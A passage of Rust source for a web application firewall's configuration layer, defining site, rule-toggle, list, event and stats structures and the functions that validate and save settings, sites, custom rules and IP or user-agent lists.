use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap, VecDeque};
use std::fs::{self, OpenOptions};
use std::io::Write;
use std::net::{IpAddr, SocketAddr};
use std::path::Path;
use std::sync::{Arc, Mutex, OnceLock, RwLock};
use std::time::{Duration, SystemTime, UNIX_EPOCH};
use tokio::io::{copy_bidirectional, AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{Notify, Semaphore};
use tokio_rustls::rustls::ServerConfig;
use tokio_rustls::TlsAcceptor;

const WAF_CONFIG_FILE: &str = "/etc/cero-ve/waf-config.json";
const WAF_EVENTS_FILE: &str = "/var/lib/cero-ve/waf-events.jsonl";
const WAF_THREAT_IPS_FILE: &str = "/var/lib/cero-ve/waf-threat-ips.txt";
const WAF_STATS_FILE: &str = "/var/lib/cero-ve/waf-stats.json";
const WAF_TEMP_BANS_FILE: &str = "/var/lib/cero-ve/waf-temp-bans.json";
const WAF_STATUS_FILE: &str = "/run/cero-waf/status.json";
const WAF_BAN_IPSET: &str = "waf_ban";
const CERO_TLS_CERT: &str = "/etc/cero-ve/tls/cert.pem";
const CERO_TLS_KEY: &str = "/etc/cero-ve/tls/key.pem";
const MAX_HEAD_BYTES: usize = 32 * 1024;
const INSPECT_BODY_BYTES: usize = 256 * 1024;
const MAX_ALLOWED_BODY_MB: u32 = 1024;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafRuleToggles {
    #[serde(default = "default_true")]
    pub sqli: bool,
    #[serde(default = "default_true")]
    pub xss: bool,
    #[serde(default = "default_true")]
    pub lfi: bool,
    #[serde(default = "default_true")]
    pub rce: bool,
    #[serde(default = "default_true")]
    pub ssrf: bool,
    #[serde(default = "default_true")]
    pub scanner_ua: bool,
    #[serde(default = "default_true")]
    pub bad_methods: bool,
    #[serde(default = "default_true")]
    pub cc_limit: bool,
    #[serde(default = "default_true")]
    pub response_leak_check: bool,
}

fn default_true() -> bool {
    true
}

impl Default for WafRuleToggles {
    fn default() -> Self {
        Self {
            sqli: true,
            xss: true,
            lfi: true,
            rce: true,
            ssrf: true,
            scanner_ua: true,
            bad_methods: true,
            cc_limit: true,
            response_leak_check: true,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct PathRateLimit {
    pub path_prefix: String,
    pub rpm: u32,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafSite {
    pub id: String,
    pub name: String,
    pub domain: String,
    pub upstream: String,
    #[serde(default = "default_log_mode")]
    pub mode: String, // "log" | "block" | "off"
    #[serde(default = "default_true")]
    pub enabled: bool,
    #[serde(default = "default_rpm")]
    pub rate_limit_rpm: u32,
    #[serde(default = "default_body_mb")]
    pub max_body_mb: u32,
    #[serde(default)]
    pub disabled_rules: Vec<String>,
    #[serde(default)]
    pub allow_paths: Vec<String>,
    #[serde(default)]
    pub blocked_countries: Vec<String>,
    #[serde(default)]
    pub allowed_methods: Vec<String>,
    #[serde(default)]
    pub path_rate_limits: Vec<PathRateLimit>,
    #[serde(default)]
    pub csp: String,
    #[serde(default)]
    pub comment: String,
}

fn default_log_mode() -> String {
    "log".into()
}
fn default_rpm() -> u32 {
    120
}
fn default_body_mb() -> u32 {
    16
}
fn default_listen() -> String {
    "0.0.0.0:8088".into()
}
fn default_block_status() -> u16 {
    403
}
fn default_max_events() -> usize {
    2000
}
fn default_auto_ban_threshold() -> u32 {
    10
}
fn default_auto_ban_minutes() -> u32 {
    15
}
fn default_bruteforce_threshold() -> u32 {
    10
}
fn default_max_conns() -> usize {
    256
}
fn default_alert_cooldown() -> u64 {
    60
}
fn default_trusted_proxies() -> Vec<String> {
    vec![
        "127.0.0.1/32".into(),
        "::1/128".into(),
        "10.0.0.0/8".into(),
        "172.16.0.0/12".into(),
        "192.168.0.0/16".into(),
    ]
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafCustomRule {
    pub id: String,
    pub name: String,
    pub field: String, // "uri" | "query" | "ua" | "header" | "body" | "any"
    pub pattern: String,
    #[serde(default = "default_custom_risk")]
    pub risk_type: String,
    #[serde(default = "default_log_mode")]
    pub action: String, // "log" | "block"
    #[serde(default = "default_true")]
    pub enabled: bool,
}

fn default_custom_risk() -> String {
    "custom".into()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafListEntry {
    pub id: String,
    pub value: String,
    #[serde(default)]
    pub comment: String,
    #[serde(default)]
    pub created_at: u64,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct WafLists {
    #[serde(default)]
    pub ip_white: Vec<WafListEntry>,
    #[serde(default)]
    pub ip_black: Vec<WafListEntry>,
    #[serde(default)]
    pub ua_white: Vec<WafListEntry>,
    #[serde(default)]
    pub ua_black: Vec<WafListEntry>,
    #[serde(default)]
    pub url_white: Vec<WafListEntry>,
    #[serde(default)]
    pub url_black: Vec<WafListEntry>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafConfig {
    #[serde(default)]
    pub enabled: bool,
    #[serde(default = "default_listen")]
    pub listen_addr: String,
    #[serde(default = "default_log_mode")]
    pub default_mode: String,
    #[serde(default = "default_rpm")]
    pub default_rate_limit_rpm: u32,
    #[serde(default = "default_body_mb")]
    pub default_max_body_mb: u32,
    #[serde(default = "default_block_status")]
    pub block_status: u16,
    #[serde(default = "default_max_events")]
    pub max_events: usize,
    #[serde(default = "default_auto_ban_threshold")]
    pub auto_ban_threshold: u32,
    #[serde(default = "default_auto_ban_minutes")]
    pub auto_ban_minutes: u32,
    #[serde(default)]
    pub auto_ban_sync_nft: bool,
    #[serde(default = "default_true")]
    pub bruteforce_enabled: bool,
    #[serde(default = "default_bruteforce_threshold")]
    pub bruteforce_threshold: u32,
    #[serde(default = "default_max_conns")]
    pub max_concurrent_conns: usize,
    #[serde(default)]
    pub blocked_countries: Vec<String>,
    #[serde(default)]
    pub alerts_enabled: bool,
    #[serde(default = "default_alert_cooldown")]
    pub alert_cooldown_secs: u64,
    #[serde(default)]
    pub challenge_on_cc: bool,
    #[serde(default)]
    pub tls_enabled: bool,
    #[serde(default)]
    pub tls_use_cero_cert: bool,
    #[serde(default)]
    pub tls_cert_path: String,
    #[serde(default)]
    pub tls_key_path: String,
    #[serde(default = "default_trusted_proxies")]
    pub trusted_proxies: Vec<String>,
    #[serde(default)]
    pub geoip_csv_path: String,
    #[serde(default = "default_true")]
    pub security_headers_enabled: bool,
    #[serde(default = "default_true")]
    pub strip_server_headers: bool,
    #[serde(default)]
    pub anomaly_threshold: u32,
    #[serde(default)]
    pub threat_feed_urls: Vec<String>,
    #[serde(default)]
    pub rules: WafRuleToggles,
    #[serde(default)]
    pub custom_rules: Vec<WafCustomRule>,
    #[serde(default)]
    pub lists: WafLists,
    #[serde(default)]
    pub sites: Vec<WafSite>,
}

impl Default for WafConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            listen_addr: default_listen(),
            default_mode: default_log_mode(),
            default_rate_limit_rpm: default_rpm(),
            default_max_body_mb: default_body_mb(),
            block_status: default_block_status(),
            max_events: default_max_events(),
            auto_ban_threshold: default_auto_ban_threshold(),
            auto_ban_minutes: default_auto_ban_minutes(),
            auto_ban_sync_nft: false,
            bruteforce_enabled: true,
            bruteforce_threshold: default_bruteforce_threshold(),
            max_concurrent_conns: default_max_conns(),
            blocked_countries: Vec::new(),
            alerts_enabled: false,
            alert_cooldown_secs: default_alert_cooldown(),
            challenge_on_cc: false,
            tls_enabled: false,
            tls_use_cero_cert: false,
            tls_cert_path: String::new(),
            tls_key_path: String::new(),
            trusted_proxies: default_trusted_proxies(),
            geoip_csv_path: String::new(),
            security_headers_enabled: true,
            strip_server_headers: true,
            anomaly_threshold: 0,
            threat_feed_urls: Vec::new(),
            rules: WafRuleToggles::default(),
            custom_rules: Vec::new(),
            lists: WafLists::default(),
            sites: Vec::new(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafEvent {
    pub ts: u64,
    pub client_ip: String,
    #[serde(default)]
    pub country: String,
    #[serde(default)]
    pub country_name: String,
    #[serde(default)]
    pub lat: Option<f64>,
    #[serde(default)]
    pub lon: Option<f64>,
    pub host: String,
    pub method: String,
    pub uri: String,
    pub risk_type: String,
    pub rule_id: String,
    pub rule_name: String,
    pub action: String, // "blocked" | "logged"
    pub site_id: String,
    #[serde(default)]
    pub ua: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct WafStats {
    pub total_requests: u64,
    pub blocked_requests: u64,
    pub logged_requests: u64,
    pub per_site_requests: BTreeMap<String, u64>,
    pub per_site_blocked: BTreeMap<String, u64>,
    #[serde(default)]
    pub reset_epoch: u64,
}

#[derive(Debug, Clone, Serialize)]
pub struct WafDecision {
    pub action: String, // "allow" | "log" | "block"
    pub risk_type: String,
    pub rule_id: String,
    pub rule_name: String,
    pub status_code: u16,
}

#[derive(Debug, Clone, Serialize)]
pub struct WafGeoEntry {
    pub cidr: String,
    pub country_code: String,
    pub country_name: String,
    pub lat: f64,
    pub lon: f64,
}

#[derive(Debug, Clone, Default)]
pub struct WafGeoIndex {
    // Sorted non-overlapping/start-ordered ranges pointing into deduped country metadata.
    pub v4: Vec<(u32, u32, usize)>,
    pub v6: Vec<(u128, u128, usize)>,
    pub meta: Vec<(String, String, f64, f64)>,
}

impl WafGeoIndex {
    pub fn len(&self) -> usize {
        self.v4.len() + self.v6.len()
    }
    pub fn is_empty(&self) -> bool {
        self.v4.is_empty() && self.v6.is_empty()
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafTempBan {
    pub ip: String,
    pub reason: String,
    pub expires_at: u64,
    pub hits: u32,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafRuntimeStatus {
    pub running: bool,
    pub listen_addr: String,
    pub last_error: String,
    pub geoip_loaded: usize,
    #[serde(default)]
    pub mode: String, // "standalone" | "embedded"
    #[serde(default)]
    pub tls_enabled: bool,
    #[serde(default)]
    pub updated_at: u64,
}

#[derive(Debug, Clone, Serialize)]
pub struct WafTopItem {
    pub key: String,
    pub count: u64,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub extra: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct WafGeoPoint {
    pub country: String,
    pub country_name: String,
    pub lat: f64,
    pub lon: f64,
    pub count: u64,
}

#[derive(Debug, Clone, Serialize)]
pub struct WafOverview {
    pub status: WafRuntimeStatus,
    pub total_requests: u64,
    pub blocked_requests: u64,
    pub logged_requests: u64,
    pub active_sites: usize,
    pub total_sites: usize,
    pub banned_ips: usize,
    pub temp_bans: Vec<WafTempBan>,
    pub top_ips: Vec<WafTopItem>,
    pub top_types: Vec<WafTopItem>,
    pub top_uris: Vec<WafTopItem>,
    pub hourly_24h: Vec<WafTopItem>,
    pub countries: Vec<WafTopItem>,
    pub geo_points: Vec<WafGeoPoint>,
    pub recent_events: Vec<WafEvent>,
}

struct WafShared {
    config: RwLock<WafConfig>,
    stats: Mutex<WafStats>,
    rates: Mutex<HashMap<(String, String), VecDeque<u64>>>,
    strikes: Mutex<HashMap<String, VecDeque<u64>>>,
    temp_bans: Mutex<HashMap<String, WafTempBan>>,
    alert_ts: Mutex<HashMap<String, u64>>,
    geoip: RwLock<WafGeoIndex>,
    threat_ips: RwLock<Vec<String>>,
    runtime: Mutex<WafRuntimeStatus>,
    events_lock: Mutex<()>,
    notify: Notify,
}

static WAF_SHARED: OnceLock<Arc<WafShared>> = OnceLock::new();

fn now_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

fn gen_id(prefix: &str) -> String {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    format!("{prefix}-{:x}", nanos & 0xffff_ffff_ffff)
}

fn shared() -> Arc<WafShared> {
    WAF_SHARED
        .get_or_init(|| {
            let cfg = load_config_disk();
            let stats = load_stats_disk();
            let geoip = load_geoip_csv(&cfg.geoip_csv_path);
            let geo_len = geoip.len();
            Arc::new(WafShared {
                config: RwLock::new(cfg.clone()),
                stats: Mutex::new(stats),
                rates: Mutex::new(HashMap::new()),
                strikes: Mutex::new(HashMap::new()),
                temp_bans: Mutex::new(HashMap::new()),
                alert_ts: Mutex::new(HashMap::new()),
                geoip: RwLock::new(geoip),
                threat_ips: RwLock::new(load_threat_ips_disk()),
                runtime: Mutex::new(WafRuntimeStatus {
                    running: false,
                    listen_addr: cfg.listen_addr,
                    last_error: String::new(),
                    geoip_loaded: geo_len,
                    mode: "embedded".into(),
                    tls_enabled: cfg.tls_enabled,
                    updated_at: now_secs(),
                }),
                events_lock: Mutex::new(()),
                notify: Notify::new(),
            })
        })
        .clone()
}

fn write_atomic_file(path: &str, content: &str) -> Result<(), String> {
    let p = Path::new(path);
    if let Some(parent) = p.parent() {
        fs::create_dir_all(parent).map_err(|e| e.to_string())?;
    }
    let tmp = format!("{path}.tmp");
    fs::write(&tmp, content).map_err(|e| e.to_string())?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&tmp, fs::Permissions::from_mode(0o600));
    }
    fs::rename(&tmp, p).map_err(|e| e.to_string())
}

fn load_config_disk() -> WafConfig {
    fs::read_to_string(WAF_CONFIG_FILE)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default()
}

fn load_stats_disk() -> WafStats {
    fs::read_to_string(WAF_STATS_FILE)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default()
}

fn save_stats_disk(stats: &WafStats) {
    if let Ok(json) = serde_json::to_string(stats) {
        let _ = write_atomic_file(WAF_STATS_FILE, &json);
    }
}

pub fn get_config() -> WafConfig {
    shared().config.read().map(|g| g.clone()).unwrap_or_default()
}

fn read_external_status() -> Option<WafRuntimeStatus> {
    let raw = fs::read_to_string(WAF_STATUS_FILE).ok()?;
    let st: WafRuntimeStatus = serde_json::from_str(&raw).ok()?;
    if now_secs().saturating_sub(st.updated_at) <= 6 {
        Some(st)
    } else {
        None
    }
}

fn write_external_status(rt: &WafRuntimeStatus) {
    if let Ok(json) = serde_json::to_string(rt) {
        let _ = write_atomic_file(WAF_STATUS_FILE, &json);
    }
}

fn load_temp_bans_disk() -> HashMap<String, WafTempBan> {
    let now = now_secs();
    let mut map: HashMap<String, WafTempBan> = fs::read_to_string(WAF_TEMP_BANS_FILE)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default();
    map.retain(|_, b| b.expires_at > now);
    map
}

fn save_temp_bans_disk(map: &HashMap<String, WafTempBan>) {
    if let Ok(json) = serde_json::to_string(map) {
        let _ = write_atomic_file(WAF_TEMP_BANS_FILE, &json);
    }
}

pub fn get_runtime_status() -> WafRuntimeStatus {
    if let Some(ext) = read_external_status() {
        return ext;
    }
    shared()
        .runtime
        .lock()
        .map(|g| g.clone())
        .unwrap_or(WafRuntimeStatus {
            running: false,
            listen_addr: default_listen(),
            last_error: String::new(),
            geoip_loaded: 0,
            mode: "embedded".into(),
            tls_enabled: false,
            updated_at: now_secs(),
        })
}

pub fn validate_mode(mode: &str) -> Result<String, String> {
    match mode.trim().to_ascii_lowercase().as_str() {
        "log" | "log-only" => Ok("log".into()),
        "block" => Ok("block".into()),
        "off" => Ok("off".into()),
        other => Err(format!("Invalid WAF mode '{other}' (use log, block, or off)")),
    }
}

pub fn validate_upstream(upstream: &str) -> Result<String, String> {
    let raw = upstream.trim().trim_end_matches('/');
    if raw.contains('\r') || raw.contains('\n') || raw.chars().any(char::is_whitespace) {
        return Err("Upstream URL contains invalid whitespace or control characters".into());
    }
    let Some(rest) = raw.strip_prefix("http://") else {
        return Err("Upstream URL must start with http:// (e.g. http://172.16.1.253:80)".into());
    };
    if rest.is_empty() || rest.contains('/') || rest.contains('@') || rest.contains('?') {
        return Err("Upstream URL must be http://host:port without path or credentials".into());
    }
    let (host, port_str) = if rest.starts_with('[') {
        let Some(end) = rest.find(']') else {
            return Err("Invalid IPv6 upstream host".into());
        };
        let h = &rest[..=end];
        let p = rest[end + 1..].strip_prefix(':').unwrap_or("80");
        (h, p)
    } else if let Some((h, p)) = rest.rsplit_once(':') {
        (h, p)
    } else {
        (rest, "80")
    };
    let port: u16 = port_str
        .parse()
        .map_err(|_| format!("Invalid upstream port '{port_str}'"))?;
    if port == 0 || host.is_empty() {
        return Err("Upstream host and port (1..65535) are required".into());
    }
    Ok(format!("http://{host}:{port}"))
}

pub fn validate_domain(domain: &str) -> Result<String, String> {
    let d = domain.trim().to_ascii_lowercase();
    let d = d.strip_suffix('.').unwrap_or(&d);
    if d.is_empty() || d.len() > 253 {
        return Err("Domain must be 1..253 characters".into());
    }
    let check = d.strip_prefix("*.").unwrap_or(d);
    if check.is_empty()
        || !check
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
        || check.starts_with('.')
        || check.ends_with('.')
    {
        return Err(format!("Invalid domain '{domain}'"));
    }
    Ok(d.to_string())
}

fn save_and_reload(cfg: WafConfig) -> Result<WafConfig, String> {
    let _: SocketAddr = cfg
        .listen_addr
        .parse()
        .map_err(|_| format!("Invalid listen address '{}'", cfg.listen_addr))?;
    if cfg.default_max_body_mb == 0 || cfg.default_max_body_mb > MAX_ALLOWED_BODY_MB {
        return Err(format!("Max body MiB must be 1..{MAX_ALLOWED_BODY_MB}"));
    }
    if !matches!(cfg.block_status, 400 | 403 | 406 | 429 | 444) {
        return Err("Block status must be 400, 403, 406, 429, or 444".into());
    }
    let json = serde_json::to_string_pretty(&cfg).map_err(|e| e.to_string())?;
    write_atomic_file(WAF_CONFIG_FILE, &json)?;
    let geoip = load_geoip_csv(&cfg.geoip_csv_path);
    let geo_len = geoip.len();
    let st = shared();
    if let Ok(mut g) = st.config.write() {
        *g = cfg.clone();
    }
    if let Ok(mut g) = st.geoip.write() {
        *g = geoip;
    }
    if let Ok(mut rt) = st.runtime.lock() {
        rt.geoip_loaded = geo_len;
    }
    st.notify.notify_waiters();
    Ok(cfg)
}

#[derive(Debug, Deserialize)]
pub struct WafSettingsUpdate {
    pub enabled: Option<bool>,
    pub listen_addr: Option<String>,
    pub default_mode: Option<String>,
    pub default_rate_limit_rpm: Option<u32>,
    pub default_max_body_mb: Option<u32>,
    pub block_status: Option<u16>,
    pub max_events: Option<usize>,
    pub auto_ban_threshold: Option<u32>,
    pub auto_ban_minutes: Option<u32>,
    pub auto_ban_sync_nft: Option<bool>,
    pub bruteforce_enabled: Option<bool>,
    pub bruteforce_threshold: Option<u32>,
    pub max_concurrent_conns: Option<usize>,
    pub blocked_countries: Option<Vec<String>>,
    pub alerts_enabled: Option<bool>,
    pub alert_cooldown_secs: Option<u64>,
    pub challenge_on_cc: Option<bool>,
    pub tls_enabled: Option<bool>,
    pub tls_use_cero_cert: Option<bool>,
    pub tls_cert_path: Option<String>,
    pub tls_key_path: Option<String>,
    pub trusted_proxies: Option<Vec<String>>,
    pub geoip_csv_path: Option<String>,
    pub security_headers_enabled: Option<bool>,
    pub strip_server_headers: Option<bool>,
    pub anomaly_threshold: Option<u32>,
    pub threat_feed_urls: Option<Vec<String>>,
}

pub fn update_settings(req: WafSettingsUpdate) -> Result<WafConfig, String> {
    let mut cfg = get_config();
    if let Some(v) = req.enabled {
        cfg.enabled = v;
    }
    if let Some(v) = req.listen_addr {
        let trimmed = v.trim();
        let _: SocketAddr = trimmed
            .parse()
            .map_err(|_| format!("Invalid listen address '{trimmed}'"))?;
        cfg.listen_addr = trimmed.into();
    }
    if let Some(v) = req.default_mode {
        let m = validate_mode(&v)?;
        if m == "off" {
            return Err("Default mode must be 'log' or 'block'".into());
        }
        cfg.default_mode = m;
    }
    if let Some(v) = req.default_rate_limit_rpm {
        cfg.default_rate_limit_rpm = v.clamp(1, 100_000);
    }
    if let Some(v) = req.default_max_body_mb {
        cfg.default_max_body_mb = v.clamp(1, MAX_ALLOWED_BODY_MB);
    }
    if let Some(v) = req.block_status {
        cfg.block_status = v;
    }
    if let Some(v) = req.max_events {
        cfg.max_events = v.clamp(100, 20_000);
    }
    if let Some(v) = req.auto_ban_threshold {
        cfg.auto_ban_threshold = v.min(10_000);
    }
    if let Some(v) = req.auto_ban_minutes {
        cfg.auto_ban_minutes = v.clamp(1, 1440);
    }
    if let Some(v) = req.auto_ban_sync_nft {
        cfg.auto_ban_sync_nft = v;
    }
    if let Some(v) = req.bruteforce_enabled {
        cfg.bruteforce_enabled = v;
    }
    if let Some(v) = req.bruteforce_threshold {
        cfg.bruteforce_threshold = v.clamp(1, 1000);
    }
    if let Some(v) = req.max_concurrent_conns {
        cfg.max_concurrent_conns = v.clamp(16, 4096);
    }
    if let Some(list) = req.blocked_countries {
        cfg.blocked_countries = normalize_country_codes(&list);
    }
    if let Some(v) = req.alerts_enabled {
        cfg.alerts_enabled = v;
    }
    if let Some(v) = req.alert_cooldown_secs {
        cfg.alert_cooldown_secs = v.clamp(10, 3600);
    }
    if let Some(v) = req.challenge_on_cc {
        cfg.challenge_on_cc = v;
    }
    if let Some(v) = req.security_headers_enabled {
        cfg.security_headers_enabled = v;
    }
    if let Some(v) = req.strip_server_headers {
        cfg.strip_server_headers = v;
    }
    if let Some(v) = req.anomaly_threshold {
        cfg.anomaly_threshold = v.min(100);
    }
    if let Some(urls) = req.threat_feed_urls {
        cfg.threat_feed_urls = urls
            .into_iter()
            .map(|u| u.trim().to_string())
            .filter(|u| u.starts_with("https://") && u.len() <= 512)
            .take(16)
            .collect();
    }
    if let Some(v) = req.tls_enabled {
        cfg.tls_enabled = v;
    }
    if let Some(v) = req.tls_use_cero_cert {
        cfg.tls_use_cero_cert = v;
    }
    if let Some(v) = req.tls_cert_path {
        let p = v.trim().to_string();
        if !p.is_empty() && (p.contains("..") || !p.starts_with('/')) {
            return Err("TLS cert path must be an absolute path without '..'".into());
        }
        cfg.tls_cert_path = p;
    }
    if let Some(v) = req.tls_key_path {
        let p = v.trim().to_string();
        if !p.is_empty() && (p.contains("..") || !p.starts_with('/')) {
            return Err("TLS key path must be an absolute path without '..'".into());
        }
        cfg.tls_key_path = p;
    }
    if let Some(list) = req.trusted_proxies {
        let clean: Vec<String> = list
            .into_iter()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .collect();
        for c in &clean {
            if !is_valid_ip_or_cidr(c) {
                return Err(format!("Invalid trusted proxy IP/CIDR: '{c}'"));
            }
        }
        cfg.trusted_proxies = clean;
    }
    if let Some(v) = req.geoip_csv_path {
        let p = v.trim().to_string();
        if !p.is_empty() && (p.contains("..") || !p.starts_with('/')) {
            return Err("GeoIP CSV path must be an absolute path without '..'".into());
        }
        cfg.geoip_csv_path = p;
    }
    save_and_reload(cfg)
}

pub fn update_toggles(rules: WafRuleToggles) -> Result<WafConfig, String> {
    let mut cfg = get_config();
    cfg.rules = rules;
    save_and_reload(cfg)
}

fn normalize_country_codes(list: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    for item in list {
        let cc = item.trim().to_ascii_uppercase();
        if cc.len() == 2 && cc.chars().all(|c| c.is_ascii_alphabetic()) && !out.contains(&cc) {
            out.push(cc);
        }
    }
    out
}

fn normalize_string_list(list: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    for item in list {
        let v = item.trim().to_string();
        if !v.is_empty() && v.len() <= 200 && !out.contains(&v) {
            out.push(v);
        }
    }
    out
}

#[derive(Debug, Deserialize)]
pub struct WafSiteRequest {
    pub id: Option<String>,
    pub name: String,
    pub domain: String,
    pub upstream: String,
    pub mode: Option<String>,
    pub enabled: Option<bool>,
    pub rate_limit_rpm: Option<u32>,
    pub max_body_mb: Option<u32>,
    pub disabled_rules: Option<Vec<String>>,
    pub allow_paths: Option<Vec<String>>,
    pub blocked_countries: Option<Vec<String>>,
    pub allowed_methods: Option<Vec<String>>,
    pub path_rate_limits: Option<Vec<PathRateLimit>>,
    pub csp: Option<String>,
    pub comment: Option<String>,
}

pub fn upsert_site(req: WafSiteRequest) -> Result<WafConfig, String> {
    let mut cfg = get_config();
    let domain = validate_domain(&req.domain)?;
    let upstream = validate_upstream(&req.upstream)?;
    let mode = validate_mode(req.mode.as_deref().unwrap_or(&cfg.default_mode))?;
    let name = req.name.trim();
    if name.is_empty() {
        return Err("Site name is required".into());
    }
    let id = req
        .id
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
        .unwrap_or_else(|| gen_id("site"));
    if cfg.sites.iter().any(|s| s.domain == domain && s.id != id) {
        return Err(format!("Domain '{domain}' is already protected by another site"));
    }
    let site = WafSite {
        id: id.clone(),
        name: name.into(),
        domain,
        upstream,
        mode,
        enabled: req.enabled.unwrap_or(true),
        rate_limit_rpm: req.rate_limit_rpm.unwrap_or(cfg.default_rate_limit_rpm).clamp(1, 100_000),
        max_body_mb: req.max_body_mb.unwrap_or(cfg.default_max_body_mb).clamp(1, MAX_ALLOWED_BODY_MB),
        disabled_rules: req.disabled_rules.map(|v| normalize_string_list(&v)).unwrap_or_default(),
        allow_paths: req.allow_paths.map(|v| normalize_string_list(&v)).unwrap_or_default(),
        blocked_countries: req.blocked_countries.map(|v| normalize_country_codes(&v)).unwrap_or_default(),
        allowed_methods: req
            .allowed_methods
            .map(|v| v.into_iter().map(|m| m.trim().to_ascii_uppercase()).filter(|m| !m.is_empty() && m.chars().all(|c| c.is_ascii_uppercase())).collect())
            .unwrap_or_default(),
        path_rate_limits: req
            .path_rate_limits
            .map(|v| v.into_iter().filter_map(|p| {
                let pf = p.path_prefix.trim().to_string();
                if pf.starts_with('/') && p.rpm > 0 { Some(PathRateLimit { path_prefix: pf, rpm: p.rpm.clamp(1, 100_000) }) } else { None }
            }).collect())
            .unwrap_or_default(),
        csp: req.csp.unwrap_or_default().chars().filter(|c| !matches!(c, '\r' | '\n' | '\0')).collect::<String>().trim().into(),
        comment: req.comment.unwrap_or_default().trim().into(),
    };
    if let Some(pos) = cfg.sites.iter().position(|s| s.id == id) {
        cfg.sites[pos] = site;
    } else {
        cfg.sites.push(site);
    }
    save_and_reload(cfg)
}

pub fn delete_site(id: &str) -> Result<WafConfig, String> {
    let mut cfg = get_config();
    let before = cfg.sites.len();
    cfg.sites.retain(|s| s.id != id);
    if cfg.sites.len() == before {
        return Err(format!("WAF site '{id}' not found"));
    }
    save_and_reload(cfg)
}

#[derive(Debug, Deserialize)]
pub struct WafCustomRuleRequest {
    pub id: Option<String>,
    pub name: String,
    pub field: String,
    pub pattern: String,
    pub risk_type: Option<String>,
    pub action: Option<String>,
    pub enabled: Option<bool>,
}

pub fn upsert_custom_rule(req: WafCustomRuleRequest) -> Result<WafConfig, String> {
    let mut cfg = get_config();
    let name = req.name.trim();
    let pattern = req.pattern.trim();
    if name.is_empty() || pattern.is_empty() {
        return Err("Rule name and pattern are required".into());
    }
    if pattern.len() > 256 {
        return Err("Pattern must be <= 256 characters".into());
    }
    let field = match req.field.trim().to_ascii_lowercase().as_str() {
        "uri" | "query" | "ua" | "header" | "body" | "any" => req.field.trim().to_ascii_lowercase(),
        other => return Err(format!("Invalid rule field '{other}'")),
    };
    let action = match req.action.as_deref().unwrap_or("block").trim().to_ascii_lowercase().as_str() {
        "log" | "block" => req.action.as_deref().unwrap_or("block").trim().to_ascii_lowercase(),
        other => return Err(format!("Invalid rule action '{other}' (use log or block)")),
    };
    let id = req
        .id
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
        .unwrap_or_else(|| gen_id("rule"));
    let rule = WafCustomRule {
        id: id.clone(),
        name: name.into(),
        field,
        pattern: pattern.into(),
        risk_type: req.risk_type.as_deref().unwrap_or("custom").trim().into(),
        action,
        enabled: req.enabled.unwrap_or(true),
    };
    if let Some(pos) = cfg.custom_rules.iter().position(|r| r.id == id) {
        cfg.custom_rules[pos] = rule;
    } else {
        cfg.custom_rules.push(rule);
    }
    save_and_reload(cfg)
}

pub fn delete_custom_rule(id: &str) -> Result<WafConfig, String> {
    let mut cfg = get_config();
    let before = cfg.custom_rules.len();
    cfg.custom_rules.retain(|r| r.id != id);
    if cfg.custom_rules.len() == before {
        return Err(format!("Custom rule '{id}' not found"));
    }
    save_and_reload(cfg)
}

fn list_mut<'a>(lists: &'a mut WafLists, kind: &str) -> Result<&'a mut Vec<WafListEntry>, String> {
    match kind {
        "ip_white" => Ok(&mut lists.ip_white),
        "ip_black" => Ok(&mut lists.ip_black),
        "ua_white" => Ok(&mut lists.ua_white),
        "ua_black" => Ok(&mut lists.ua_black),
        "url_white" => Ok(&mut lists.url_white),
        "url_black" => Ok(&mut lists.url_black),
        other => Err(format!("Unknown WAF list '{other}'")),
    }
}

pub fn add_list_entry(kind: &str, value: &str, comment: &str) -> Result<WafConfig, String> {
    let v = value.trim();
    if v.is_empty() || v.len() > 256 || v.contains('\r') || v.contains('\n') {
        return Err("List value must be 1..256 single-line characters".into());
    }
    if matches!(kind, "ip_white" | "ip_black") && !is_valid_ip_or_cidr(v) {
        return Err(format!("Invalid IP or CIDR '{v}'"));
    }
    let mut cfg = get_config();
    let target = list_mut(&mut cfg.lists, kind)?;
    if !target.iter().any(|e| e.value.eq_ignore_ascii_case(v)) {
        target.push(WafListEntry {
            id: gen_id("li"),
            value: v.into(),
            comment: comment.trim().into(),
            created_at: now_secs(),
        });
    }
    save_and_reload(cfg)
}

pub fn delete_list_entry(kind: &str, id: &str) -> Result<WafConfig, String> {
    let mut cfg = get_config();
    let target = list_mut(&mut cfg.lists, kind)?;
    let before = target.len();
    target.retain(|e| e.id != id && e.value != id);
    if target.len() == before {
        return Err(format!("Entry '{id}' not found in {kind}"));
